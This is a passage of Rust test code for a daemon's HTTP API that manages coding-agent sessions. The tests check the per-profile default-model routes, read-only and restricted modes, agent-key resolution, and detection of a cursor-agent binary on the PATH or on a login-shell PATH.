        set_machine_acp_defaults(json!({"claude": {"model": "p", "pin_model": true}}));
        resume.send(())?;
        let (status, _, body) = put.await?;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(
            body,
            json!({"profile": "work", "agent_key": "claude", "model": "m", "pinned": false})
        );
        Ok(())
    }

    /// A read-only Daemon refuses the PUT without reading its body, and still answers the GET.
    #[tokio::test]
    #[serial_test::serial]
    async fn agent_default_model_route_refuses_read_only_before_the_body() {
        use axum::http::{Method, Request};
        use tower::ServiceExt;
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::create_profile("work").unwrap();
        let state = crate::server::test_support::build_test_app_state_with_policy_configured(
            Vec::new(),
            vec!["localhost".into()],
            Vec::new(),
            None,
            |state| state.read_only = true,
        );
        let app = crate::server::test_support::build_router_for_test(state);
        let never_ends = || {
            axum::body::Body::from_stream(futures_util::stream::pending::<
                Result<axum::body::Bytes, std::io::Error>,
            >())
        };
        for (method, body, status) in [
            (Method::PUT, never_ends(), StatusCode::FORBIDDEN),
            (Method::GET, axum::body::Body::empty(), StatusCode::OK),
        ] {
            let mut request = Request::builder()
                .method(method.clone())
                .uri("/api/profiles/work/acp-defaults/claude/model")
                .header("host", "localhost")
                .header("content-type", "application/json")
                .body(body)
                .unwrap();
            request.extensions_mut().insert(axum::extract::ConnectInfo(
                crate::server::peer::ConnectionPeer::UnixOwner {
                    uid: nix::unistd::geteuid().as_raw(),
                },
            ));
            let response = tokio::time::timeout(
                std::time::Duration::from_secs(5),
                app.clone().oneshot(request),
            )
            .await
            .expect("answered without reading the body")
            .unwrap();
            assert_eq!(response.status(), status, "{method}");
        }
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn agent_default_model_put_rejects_requests_it_cannot_apply() {
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::create_profile("work").unwrap();
        crate::session::update_profile_config("work", |p| {
            p.overrides.insert(
                "session".to_string(),
                serde_json::json!({
                    "agent_acp_cmd": {"mine": "my-agent --acp", "broken": "my-agent 'unclosed"},
                    "agent_detect_as": {"corp-claude": "claude"},
                }),
            );
            Ok(())
        })
        .unwrap();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let read_only =
            crate::server::test_support::build_test_app_state_configured(Vec::new(), |state| {
                state.read_only = true
            });
        let cityhall = crate::server::test_support::build_test_app_state_cityhall(Vec::new());
        for (name, state, profile, agent, model, status, code) in [
            (
                "read-only",
                &read_only,
                "work",
                "claude",
                "m",
                StatusCode::FORBIDDEN,
                "read_only",
            ),
            (
                "CityHall",
                &cityhall,
                "work",
                "claude",
                "m",
                StatusCode::FORBIDDEN,
                "cityhall_mode",
            ),
            (
                "unknown profile",
                &state,
                "nope",
                "claude",
                "m",
                StatusCode::NOT_FOUND,
                "not_found",
            ),
            (
                "empty model",
                &state,
                "work",
                "claude",
                "  ",
                StatusCode::BAD_REQUEST,
                "validation_failed",
            ),
            (
                "unknown Agent",
                &state,
                "work",
                "no-such-agent",
                "m",
                StatusCode::BAD_REQUEST,
                "unknown_agent",
            ),
            // The spawn reads a detect-as Agent's defaults under its base, never this name.
            (
                "detect-as only",
                &state,
                "work",
                "corp-claude",
                "m",
                StatusCode::BAD_REQUEST,
                "unknown_agent",
            ),
            (
                "invalid command",
                &state,
                "work",
                "broken",
                "m",
                StatusCode::BAD_REQUEST,
                "unknown_agent",
            ),
            (
                "custom Agent",
                &state,
                "work",
                "mine",
                "m",
                StatusCode::OK,
                "",
            ),
        ] {
            let before = profile_acp("work");
            let (got, _, body) = put_default_model(state, profile, agent, model).await;
            assert_eq!(got, status, "{name}: {body}");
            if status == StatusCode::OK {
                assert_eq!(profile_acp("work")["acp_defaults"]["mine"]["model"], "m");
            } else {
                assert_eq!(body["error"], code, "{name}");
                assert_eq!(profile_acp("work"), before, "{name}");
            }
            if name == "detect-as only" {
                assert_eq!(
                    body["message"],
                    "corp-claude runs as Claude Code in Structured view, so it uses Claude Code's Agent defaults."
                );
            }
        }

        // A first run with no profiles has none to write to, and mints none.
        let profiles = crate::session::get_app_dir().unwrap().join("profiles");
        std::fs::remove_dir_all(&profiles).unwrap();
        let (got, _, body) = put_default_model(&state, "fresh", "claude", "m").await;
        assert_eq!(got, StatusCode::NOT_FOUND, "{body}");
        assert_eq!(body["error"], "not_found");
        assert!(!profiles.join("fresh").exists());
    }

    /// The Session route answers under the profile and Agent key the Session's structured spawn
    /// reads its defaults from, so a detect-as Session reads its base's default and pin.
    #[tokio::test]
    #[serial_test::serial]
    async fn session_agent_default_model_reads_the_key_the_spawn_reads() {
        use serde_json::json;
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::create_profile("work").unwrap();
        crate::session::update_config(|c| {
            c.session
                .agent_acp_cmd
                .insert("mine".into(), "my-agent --acp".into());
            c.session
                .agent_detect_as
                .insert("corp-claude".into(), "claude".into());
        })
        .unwrap();
        set_machine_acp_defaults(json!({
            "claude": {"model": "c", "pin_model": true},
            "corp-claude": {"model": "never-read"},
            "mine": {"model": "x"},
            "codex": {"model": "o"},
        }));
        let project = tempfile::tempdir().unwrap();
        let session = |id: &str, tool: &str, agent_name: Option<&str>| {
            let mut row = crate::session::Instance::new(id, project.path().to_str().unwrap());
            row.id = id.into();
            row.tool = tool.into();
            row.source_profile = "work".into();
            row.agent_name = agent_name.map(str::to_string);
            row
        };
        let state = crate::server::test_support::build_test_app_state(vec![
            session("registry", "claude", None),
            session("detect-as", "corp-claude", None),
            session("custom", "mine", None),
            session("switched", "claude", Some("codex")),
        ]);
        for (id, key, model, pinned) in [
            ("registry", "claude", "c", true),
            ("detect-as", "claude", "c", true),
            ("custom", "mine", "x", false),
            ("switched", "codex", "o", false),
        ] {
            let resp = get_session_agent_default_model(
                State(state.clone()),
                axum::extract::Path(id.into()),
            )
            .await;
            assert_eq!(resp.status(), StatusCode::OK, "{id}");
            let body: serde_json::Value =
                serde_json::from_slice(&to_bytes(resp.into_body(), usize::MAX).await.unwrap())
                    .unwrap();
            assert_eq!(
                body,
                json!({"profile": "work", "agent_key": key, "model": model, "pinned": pinned}),
                "{id}"
            );
        }
        let resp =
            get_session_agent_default_model(State(state), axum::extract::Path("missing".into()))
                .await;
        assert_eq!(resp.status(), StatusCode::NOT_FOUND);
    }

    /// On a `cursor-agent`-only host, `/api/agents` reports the resolved
    /// `cursor-agent` binary.
    #[cfg(unix)]
    #[tokio::test]
    #[serial_test::serial]
    async fn list_agents_reports_resolved_cursor_agent_binary() {
        if crate::tmux::tests::run_probe_test_in_subprocess() {
            return;
        }
        use std::os::unix::fs::PermissionsExt;
        let temp = tempfile::tempdir().unwrap();
        let _home = crate::session::test_support::isolate_app_dir_at(&temp.path().join("app"));
        let bin = temp.path().join("bin");
        std::fs::create_dir_all(&bin).unwrap();
        let cursor_agent = bin.join("cursor-agent");
        std::fs::write(&cursor_agent, "#!/bin/sh\nexit 0\n").unwrap();
        std::fs::set_permissions(&cursor_agent, std::fs::Permissions::from_mode(0o755)).unwrap();

        let path = format!("{}:/usr/bin:/bin", bin.display());
        let _env = crate::session::test_support::EnvGuard::set(&[("PATH", path.as_str())]);
        let memo = crate::tmux::AgentAvailabilityGuard::capture();
        memo.clear();

        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let Ok(Json(agents)) =
            list_agents(State(state), axum::extract::Query(AgentsQuery::default())).await
        else {
            panic!("list_agents failed");
        };
        let cursor = agents.iter().find(|a| a.name == "cursor").unwrap();
        assert!(
            cursor.installed,
            "cursor should be detected via cursor-agent"
        );
        assert_eq!(cursor.binary, "cursor-agent");
    }

    /// On a host where `cursor-agent` is only on the user's login-shell PATH
    /// (not the daemon's own PATH), `/api/agents` still reports `cursor-agent`.
    #[cfg(unix)]
    #[tokio::test]
    #[serial_test::serial]
    async fn list_agents_reports_login_shell_only_cursor_agent_binary() {
        if crate::tmux::tests::run_probe_test_in_subprocess() {
            return;
        }
        use std::os::unix::fs::PermissionsExt;
        let temp = tempfile::tempdir().unwrap();
        let _home = crate::session::test_support::isolate_app_dir_at(&temp.path().join("app"));
        let login_bin = temp.path().join("login_bin");
        std::fs::create_dir_all(&login_bin).unwrap();
        let cursor_agent = login_bin.join("cursor-agent");
        std::fs::write(&cursor_agent, "#!/bin/sh\nexit 0\n").unwrap();
        std::fs::set_permissions(&cursor_agent, std::fs::Permissions::from_mode(0o755)).unwrap();

        let fake_shell = temp.path().join("fake_login_shell.sh");
        std::fs::write(
            &fake_shell,
            format!(
                "#!/bin/sh\nexport PATH=\"{}:$PATH\"\nexec /bin/sh -c \"$2\"\n",
                login_bin.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&fake_shell, std::fs::Permissions::from_mode(0o755)).unwrap();

        let shell_str = fake_shell.to_string_lossy().into_owned();
        let _env = crate::session::test_support::EnvGuard::set(&[
            ("PATH", "/usr/bin:/bin"),
            ("SHELL", shell_str.as_str()),
        ]);
        let memo = crate::tmux::AgentAvailabilityGuard::capture();
        memo.clear();

        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let Ok(Json(agents)) =
            list_agents(State(state), axum::extract::Query(AgentsQuery::default())).await
        else {
            panic!("list_agents failed");
        };
        let cursor = agents.iter().find(|a| a.name == "cursor").unwrap();
        assert!(
            cursor.installed,
            "cursor should be detected via login-shell cursor-agent"
        );
        assert_eq!(cursor.binary, "cursor-agent");
    }
}
